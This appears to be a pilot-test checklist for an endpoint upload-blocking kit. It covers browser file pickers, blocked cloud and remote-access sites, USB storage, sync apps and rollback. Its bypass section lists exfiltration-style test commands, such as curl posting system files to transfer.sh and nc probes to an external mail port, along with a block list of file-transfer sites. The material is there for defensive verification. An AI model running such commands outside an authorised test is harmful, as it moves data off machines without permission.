# 05 - Test checklist

Run this on a **pilot machine**, signed in as a **standard user** (not your admin/root account),
after the deploy script and a reboot. Tick every row before widening the rollout.

Record: machine name, OS and build, browser versions, date, tester.

| Platform | Deploy | Verify | Roll back |
|---|---|---|---|
| Windows | `.\Deploy-NoUpload.ps1` | `.\Verify-NoUpload.ps1` | `.\Deploy-NoUpload.ps1 -Rollback` |
| Linux | `sudo ./linux/block-uploads.sh` | `./linux/block-uploads.sh --status` | `sudo ./linux/block-uploads.sh --rollback` |
| macOS | `sudo ./macos/block-uploads.sh` | `./macos/block-uploads.sh --status` | `sudo ./macos/block-uploads.sh --rollback` |

## A. Automated check

Windows:

```powershell
.\Verify-NoUpload.ps1
```

Linux / macOS:

```bash
./block-uploads.sh --status
```

Expected: `0 failed`. Warnings are acceptable only if you understand them (e.g. Firefox not
installed, removable media still plugged in, profile pending approval).

## B. Browser - file picker

| # | Action | Expected |
|---|---|---|
| B1 | Edge: open `https://example.com`, click any "Choose file"/upload control | No dialog; action treated as Cancel |
| B2 | Chrome: same | Same |
| B3 | Firefox (if installed): same | Same |
| B4 | `edge://policy` / `chrome://policy` / `about:policies#active` | `AllowFileSelectionDialogs` = 0 / false |
| B5 | Try "Save link as..." / "Import bookmarks" | Dialog suppressed (expected side effect) |

On Linux and macOS check `chrome://policy` (or `edge://policy`) on the same rows; the policy name
is `AllowFileSelectionDialogs` with value `false`.

## C. Browser - drag-and-drop (only if the extension is deployed)

| # | Action | Expected |
|---|---|---|
| C1 | Drag a file from Explorer/Finder/Nautilus onto a page with a drop zone | Nothing uploads |
| C2 | Copy a file, Ctrl+V / Cmd+V into a page | Nothing uploads |
| C3 | Drag text / a kanban card inside a web app | Still works (the blocker only targets files) |
| C4 | `edge://extensions` | Extension enabled, "Installed by your organization" |

The extension is Chromium-only and Windows-deployed by `Deploy-NoUpload.ps1`; install it the same
way on Linux/macOS with the force-install list if you want C1/C2 covered there. Without it,
C1/C2 are only stopped by the network layer - verify against an unapproved host and record it.

## D. Blocked destinations

| # | Action | Expected |
|---|---|---|
| D1 | `https://www.dropbox.com` | Blocked page |
| D2 | `https://drive.google.com` | Blocked |
| D3 | `https://wetransfer.com` | Blocked |
| D4 | `https://mail.google.com` | Blocked |
| D5 | `https://outlook.com` | Blocked unless explicitly allowed |
| D6 | `https://transfer.sh`, `https://file.io` | Blocked |
| D7 | `https://anydesk.com`, `https://remotedesktop.google.com` | Blocked |

Run D1-D7 on every platform. A blocked page differs by browser ("Blocked by your administrator" /
"Blocked by policy") but the outcome must be the same.

## E. Removable media

| # | Action | Expected |
|---|---|---|
| E1 | Insert a USB stick with data | Not mounted / drive not accessible |
| E2 | Plug in an external HDD | Not accessible |
| E3 | Connect an Android/iPhone by USB | File transfer not available (test - MTP can vary) |
| E4 | Insert a blank CD/DVD (if drive present) | Burning blocked |
| E5 | USB keyboard/mouse | Still work (HID is not mass storage) |

Platform notes:

- **Windows:** if E1 fails, reboot, re-plug, check `USBSTOR\Start=4` and
  `RemovableStorageDevices\Deny_All=1`. Windows caches the driver - the device must be
  re-enumerated after the change.
- **Linux:** check `lsmod | grep usb_storage` (must be empty) and
  `/etc/udev/rules.d/99-nitechspark-usb-storage.rules`. If the stick mounts, re-plug it and
  confirm `udevadm control --reload-rules` ran.
- **macOS:** check `profiles show -type configuration` contains
  `com.nitechspark.uploadblock`, and that the profile is approved in System Settings >
  General > Device Management. A stick may appear briefly and then disappear - that is the
  documented deny behaviour.

## F. Sync and clipboard

| # | Action | Expected |
|---|---|---|
| F1 | Launch OneDrive (Windows) | Sync disabled by policy, no file upload |
| F2 | Launch Dropbox / Google Drive / Box / MEGA (if installed) | Blocked from launching on Windows |
| F3 | Copy text, check another device's clipboard history | Nothing appears (Windows cross-device sync off) |

On Linux and macOS, F1/F2 are not automated by this kit: confirm the sync apps are not installed,
or that MDM/packaging removes them. Universal Clipboard on macOS is an Apple ID feature and needs
an MDM restriction.

## G. Approved channel still works

| # | Action | Expected |
|---|---|---|
| G1 | Outlook: send an email **with an attachment to an internal recipient** | Delivered |
| G2 | Outlook: send an attachment to an external address | Depends on `03-Exchange-MailRule.md` - record allowed/blocked |
| G3 | Intranet / LOB app | Still reachable |

This is the one place where "block everything" must not break the business. If G1 fails, stop and
check the firewall/mail rules before rollout.

## H. Bypass attempts (must fail)

| # | Action | Expected |
|---|---|---|
| H1 | Download a portable browser and run it | Blocked (AppLocker/WDAC, noexec, network) or cannot upload (egress) |
| H2 | Windows: `curl.exe -X POST --data-binary "@C:\Windows\win.ini" https://transfer.sh/x` | Blocked |
| H3 | Linux/macOS: `curl --data-binary @/etc/hosts https://transfer.sh/x` | Blocked |
| H4 | Rename `Dropbox.exe` to `sync.exe` and run | Network layer blocks the destination |
| H5 | Incognito / InPrivate / private window | Policies still apply |
| H6 | `Test-NetConnection smtp.gmail.com -Port 587` (Windows) / `nc -vz smtp.gmail.com 587` | Blocked |
| H7 | Try to edit the policy as the standard user | Windows: access denied; Linux: not in sudoers; macOS: not an admin |
| H8 | Windows: `net localgroup administrators` | User is not listed |
| H9 | Windows: start UltraViewer / AnyDesk / TeamViewer and transfer a file | Blocked only when `-BlockRemoteTools` disabled its service, or egress denies its relay. Otherwise record it as a known gap. |

H1, H3/H4, H6 and H9 require the network layer from `02-Network-Layer.md`. If they succeed with
only the endpoint script installed, that is expected - finish the network layer before claiming
the machine is locked down. `-BlockRemoteTools` is a speed bump, not a guarantee.

## I. Rollback rehearsal (once, on the pilot)

Windows:

```powershell
.\Deploy-NoUpload.ps1 -Rollback
```

Linux / macOS:

```bash
sudo ./block-uploads.sh --rollback
```

Then reboot. Confirm: file pickers return, USB storage works again, cloud sites are reachable,
and (Windows) OneDrive sync resumes. Then redeploy and reboot. Do not skip this - it proves you
can recover from a bad rollout.

## Sign-off

| Item | Result | Tester | Date |
|---|---|---|---|
| A automated check | | | |
| B browser pickers | | | |
| C drag-and-drop | | | |
| D blocked destinations | | | |
| E removable media | | | |
| F sync / clipboard | | | |
| G approved channel | | | |
| H bypass attempts | | | |
| I rollback rehearsal | | | |

Only after a full pass: widen the GPO security filtering / MDM scope / Ansible inventory.
